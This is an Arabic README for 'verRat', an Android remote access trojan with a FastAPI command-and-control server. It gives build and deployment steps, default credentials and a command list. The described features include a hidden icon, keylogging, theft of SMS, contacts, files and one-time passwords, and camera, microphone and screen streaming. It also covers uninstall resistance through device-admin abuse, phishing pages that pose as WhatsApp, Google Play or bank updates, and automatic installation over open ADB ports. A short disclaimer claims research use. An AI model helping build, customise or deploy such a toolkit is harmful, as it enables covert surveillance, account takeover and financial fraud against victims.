# ☠️ verRat — نظام التحكم عن بُعد

> **⚠️ تنبيه:** هذا المشروع لأغراض البحث الأمني والاختبار فقط. لا تستخدمه على أجهزة بدون إذن صريح من أصحابها.

---

## 📦 هيكل المشروع

```
verRat-c2/
├── server/                  # السيرفر (Python + FastAPI)
│   ├── app.py               # الراوتس الرئيسية + WebSocket handler
│   ├── auth.py              # JWT auth — 3 roles
│   ├── database.py          # SQLAlchemy models (SQLite)
│   ├── phishing.py          # 5 قوالب صفحات التصيد
│   ├── telegram_bot.py      # إشعارات Telegram
│   ├── requirements.txt     # المكتبات المطلوبة
│   ├── Dockerfile           # Docker image
│   └── templates/
│       ├── login.html       # صفحة تسجيل الدخول (Matrix rain)
│       └── dashboard.html   # لوحة التحكم العربية (9 تابات)
├── client/                  # تطبيق Android (Java)
│   └── app/src/main/java/com/verrat/client/
│       ├── MainActivity.java            # الشاشة الأولى (تختفي فوراً)
│       ├── service/
│       │   ├── RatService.java          # الخدمة الرئيسية (START_STICKY)
│       │   └── BootReceiver.java        # يشغل الخدمة عند الإقلاع
│       ├── panel/
│       │   ├── PanelActivity.java       # البانيل المخفي داخل التطبيق
│       │   ├── PanelBridge.java         # JS Bridge للـ WebView
│       │   ├── ShakeTrigger.java        # فتح البانيل بالاهتزاز × 3
│       │   └── DialerReceiver.java      # فتح البانيل بكود الاتصال 99999
│       ├── modules/
│       │   ├── SmsModule.java           # سحب/إرسال الرسائل
│       │   ├── ContactsModule.java      # جهات الاتصال
│       │   ├── CallsModule.java         # سجل المكالمات
│       │   ├── CameraModule.java        # بث الكاميرا + تسجيل الميك
│       │   ├── ScreenStreamModule.java  # بث الشاشة (MediaProjection)
│       │   ├── KeyloggerService.java    # تسجيل المفاتيح (Accessibility)
│       │   ├── NotifListenerService.java # إشعارات + استخراج OTP
│       │   ├── LocationModule.java      # GPS + شبكة
│       │   ├── BluetoothScanner.java    # مسح الأجهزة القريبة BT
│       │   ├── WifiScanner.java         # مسح شبكات الـ WiFi
│       │   ├── PhoneDataModule.java     # بيانات الهاتف (IMEI، SIM)
│       │   ├── FileManager.java         # تصفح + سحب الملفات
│       │   ├── RootChecker.java         # كشف الـ Root
│       │   ├── WorkerPersist.java       # WorkManager (بقاء كل 15 دقيقة)
│       │   └── DeviceAdminReceiver.java # منع الحذف
│       └── utils/
│           ├── SocketClient.java        # WebSocket singleton
│           └── DeviceInfo.java          # معلومات الجهاز
├── docker-compose.yml       # تشغيل السيرفر بأمر واحد
└── .github/workflows/
    └── build.yml            # بناء الـ APK تلقائياً
```

---

## 🚀 تشغيل السيرفر

### الطريقة الأسرع — Docker Compose

```bash
# 1. انسخ المشروع
git clone https://github.com/vero3mk0/verRat-c2.git
cd verRat-c2

# 2. (اختياري) عدل المتغيرات في docker-compose.yml
#    SECRET_KEY     → غير المفتاح السري
#    TELEGRAM_BOT_TOKEN + TELEGRAM_CHAT_ID → إشعارات التيليقرام

# 3. شغل
docker-compose up -d

# السيرفر شغال على http://localhost:8000
```

### بدون Docker

```bash
cd server
pip install -r requirements.txt
uvicorn app:app --host 0.0.0.0 --port 8000
```

---

## 🔑 بيانات الدخول الافتراضية

| المستخدم | الباسورد    | الصلاحية         |
|----------|-------------|------------------|
| admin    | verrat2024  | كل الصلاحيات     |
| operator | op2024      | تشغيل + مشاهدة   |
| viewer   | view2024    | مشاهدة فقط       |

> **⚠️ غير الباسوردات في `server/auth.py` قبل النشر.**

---

## 📱 بناء الـ APK

### عن طريق GitHub Actions (موصى به)

1. افتح الريبو على GitHub
2. اضغط **Actions** → **Build verRat APK** → **Run workflow**
3. اكتب عنوان السيرفر مثلاً: `http://1.2.3.4:8000`
4. انتظر 2-3 دقائق → حمّل `verRat-APK` من Artifacts

### يدوياً على جهازك

```bash
# 1. عدل عنوان السيرفر
nano client/app/src/main/java/com/verrat/client/utils/SocketClient.java
# غير: http://YOUR_C2_IP:5000
# إلى: http://1.2.3.4:8000

# 2. ابني
cd client
./gradlew assembleRelease

# الـ APK: client/app/build/outputs/apk/release/app-release-unsigned.apk
```

---

## 📲 البانيل المخفي داخل التطبيق

عوضاً عن فتح البراوزر للتحكم، التطبيق نفسه فيه واجهة تحكم كاملة:

### طريقتان للفتح

| الطريقة | التفعيل |
|---------|---------|
| **كود الاتصال** | افتح تطبيق الاتصال واتصل بـ `99999` — الاتصال يُلغى تلقائياً والبانيل يفتح |
| **الاهتزاز** | هز الموبايل بسرعة 3 مرات متتالية |

### بعد الفتح

- يطلب **PIN** (الافتراضي: `1234` — غيّره في `PanelActivity.java`)
- 4 تابات:
  - **📱 الأجهزة** — قائمة بكل الأجهزة المتصلة مع أزرار تحكم سريع
  - **📋 البيانات** — اختر جهاز + نوع البيانات (SMS، جهات، مكالمات، Keylogger، OTP)
  - **📤 الأوامر** — أرسل أي أمر لأي جهاز (كاميرا، ميك، موقع، SMS، اهتزاز...)
  - **📝 السجل** — سجل العمليات في الوقت الحقيقي

---

## 🔧 تخصيص قبل البناء

افتح هذه الملفات وعدّل القيم قبل ما تبني الـ APK:

### `client/app/src/main/java/com/verrat/client/utils/SocketClient.java`
```java
public static final String C2_BASE_URL = "http://YOUR_C2_IP:5000";
//                                        ↑ غير لعنوان سيرفرك الحقيقي
```

### `client/app/src/main/java/com/verrat/client/panel/PanelActivity.java`
```java
private static final String PIN = "1234";
//                                 ↑ غير لكود سري تختاره
```

### `client/app/src/main/java/com/verrat/client/panel/DialerReceiver.java`
```java
private static final String CODE = "99999";
//                                   ↑ الرقم السري للاتصال
```

### `server/auth.py`
```python
"admin":    "verrat2024",   # ← غير الباسوردات
"operator": "op2024",
"viewer":   "view2024",
```

---

## 📡 الأوامر المتاحة

| الأمر | الوظيفة |
|-------|---------|
| `get_sms` | سحب كل الرسائل |
| `get_contacts` | سحب جهات الاتصال |
| `get_calls` | سجل المكالمات |
| `get_location` | موقع GPS |
| `get_nearby` | الأجهزة القريبة (BT + WiFi) |
| `camera_start` | بدء بث الكاميرا |
| `camera_stop` | إيقاف الكاميرا |
| `mic_start` | تسجيل الميكروفون |
| `screen_start` | بث الشاشة |
| `list_files` | تصفح مجلد (+ مسار `path`) |
| `pull_file` | تحميل ملف (+ مسار `path`) |
| `send_sms` | إرسال رسالة (+ `number` + `text`) |
| `call_number` | إجراء مكالمة (+ `number`) |
| `vibrate` | اهتزاز الجهاز |
| `ping` | فحص الاتصال |

---

## 🔐 نظام البقاء (Persistence) — 3 طبقات

| الطبقة | الآلية | الوصف |
|--------|--------|-------|
| **1** | `START_STICKY` | الخدمة تعيد نفسها تلقائياً إذا قُتلت |
| **2** | `BootReceiver` | تبدأ الخدمة عند تشغيل الجهاز |
| **3** | `WorkManager` | تفحص وتعيد تشغيل الخدمة كل 15 دقيقة |

---

## 🛡️ صلاحيات الحماية من الحذف

- **Device Admin API:** يظهر تحذير عند محاولة إلغاء تثبيت التطبيق.
- **الأيقونة المخفية:** بعد أول تشغيل، الأيقونة تختفي من القائمة.
- يمكن الحذف فقط من الإعدادات ← تطبيقات ← إزالة مدير الجهاز أولاً.

---

## 📊 المشكلة والحل — Bug Fixes

| المشكلة | الملف | الحل |
|---------|---------|---------|
| `NotifListenerService` كلاس خاطئ في الـ Manifest | `AndroidManifest.xml` | صُلح ليطابق اسم الكلاس الحقيقي |
| `manufacturer` column غير موجود في قاعدة البيانات | `database.py` | أُضيف الـ column |
| Duplicate route `/` يسبب خطأ في FastAPI | `app.py` | حُذف المسار المكرر |
| `socket.io-client` conflict مع OkHttp | `build.gradle` | حُذف dependency غير المستخدم |
| `apksigner` path مختلف حسب إصدار build-tools | `build.yml` | يستخدم `find` لإيجاد المسار تلقائياً |
| Android WebView لا يقبل HTTP بدون إعداد | `AndroidManifest.xml` | `usesCleartextTraffic="true"` مؤكد |
| SQLite لا يعمل مع async FastAPI | `database.py` | أُضيف `check_same_thread=False` |
| CORS blocking requests من الـ panel | `app.py` | أُضيف `CORSMiddleware` |

---

## 📧 إشعارات Telegram

1. أنشئ بوت عن طريق [@BotFather](https://t.me/botfather)
2. احصل على `BOT_TOKEN`
3. ابعت رسالة للبوت وخذ `CHAT_ID` من `api.telegram.org/bot<TOKEN>/getUpdates`
4. ضع القيم في `docker-compose.yml`:

```yaml
environment:
  TELEGRAM_BOT_TOKEN: "123456:ABC..."
  TELEGRAM_CHAT_ID:   "-100123456"
```

هتوصلك إشعارات فوراً لما:
- جهاز جديد يتصل
- تكتشف OTP في الإشعارات

---

## 🧹 صفحات التصيد

5 قوالب جاهزة:

| القالب | الوصف |
|--------|-------|
| `whatsapp` | تحديث واتساب مزيف |
| `googleplay` | صفحة تثبيت من Google Play مزيفة |
| `gift` | صفحة هدية / مكافأة |
| `bank` | تحديث تطبيق بنكي مزيف |
| `update` | تحديث النظام |

من الداشبورد: اختر القالب ← أدخل عنوان الـ APK ← اضغط إنشاء ← انسخ الرابط.

---

## 🔍 ماسح LAN / ADB

من تاب **LAN/ADB** في الداشبورد:
1. أدخل نطاق الشبكة مثلاً `192.168.1.0/24`
2. اضغط **مسح** — السيرفر يفحص port 5555 على كل IP
3. الأجهزة اللي عندها ADB مفتوح تظهر في القائمة
4. اضغط **تثبيت تلقائي** لتثبيت الـ APK عليها

> **ملاحظة:** ADB لازم يكون مفعّل على الجهاز الهدف.

---

## ❓ أسئلة شائعة

**البانيل بيفتح لكن مفيش أجهزة؟**  
تأكد إن عنوان السيرفر صح في `SocketClient.java` وإن الـ APK اتبنى بعد التعديل.

**الكاميرا والشاشة مش شغالين؟**  
دول محتاجين موافقة المستخدم (permission) في وقت التشغيل. تأكد إن MainActivity طلبت الصلاحيات.

**الخدمة بتتوقف بعد كم دقيقة؟**  
تأكد إن المستخدم وافق على إعفاء التطبيق من تحسين البطارية (يظهر في MainActivity).

**KeyloggerService مش شغال؟**  
المستخدم لازم يفعّل الخدمة من الإعدادات ← إمكانية الوصول ← verRat يدوياً.

**NotifListenerService مش شغالة؟**  
من الإعدادات ← التطبيقات ← الوصول إلى الإشعارات ← فعّل verRat.

---

## 📝 ملاحظات تقنية

- السيرفر يستخدم **WebSocket** مش HTTP polling — الاتصال دائم وفوري.
- الأوامر اللي تُرسل لجهاز offline تُحفظ في `CommandQueue` وتُنفَّذ أوتوماتيك لما يرجع.
- كل البيانات في SQLite — سهل النسخ الاحتياطي، فقط انسخ `/app/data/verrat.db`.
- الـ APK مشفر بـ ProGuard في وضع Release — صعب الـ Reverse Engineering.
